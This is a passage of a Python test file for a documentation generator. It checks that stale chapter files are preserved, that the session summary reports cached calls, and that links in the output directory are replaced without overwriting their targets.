    (tmp_path / "09_gone.md").write_text("still here", encoding="utf-8")
    write_chapter_files(_chapters(), "myrepo", str(tmp_path), [], generated_at="2026-08-31")
    assert (tmp_path / "09_gone.md").read_text(encoding="utf-8") == "still here"


def test_format_session_summary_says_how_many_of_a_labels_calls_were_cached():
    """A local-cache hit is recorded as a zero-token call, so '6 calls' could
    mean one live call and five cached ones with nothing on the line to say
    so (coderay-fxs.1)."""
    usage = [_usage("write-chapter", output_tokens=1_000)] + [
        _usage("write-chapter", cached=True) for _ in range(5)] + [_usage("select-files")]
    out = format_session_summary(usage, wall_seconds=1.0)
    assert "6 calls (5 cached)" in _call_line(out, "write-chapter")
    assert "cached" not in _call_line(out, "select-files")


@pytest.mark.parametrize("hard", [False, True])
def test_write_chapter_files_replaces_a_link_and_leaves_its_target_alone(tmp_path, hard):
    out = tmp_path / "out"
    out.mkdir()
    keep = tmp_path / "keep.txt"
    keep.write_text("keep", encoding="utf-8")
    names = [ch["filename"] for ch in _chapters()]
    names += [n.replace(".md", ".html") for n in names]
    for name in names:
        (out / name).hardlink_to(keep) if hard else (out / name).symlink_to(keep)

    write_chapter_files(_chapters(), "myrepo", str(out), [], generated_at="2026-08-31")

    assert keep.read_text(encoding="utf-8") == "keep"
    for name in names:
        assert not (out / name).is_symlink() and (out / name).read_text(encoding="utf-8") != "keep"
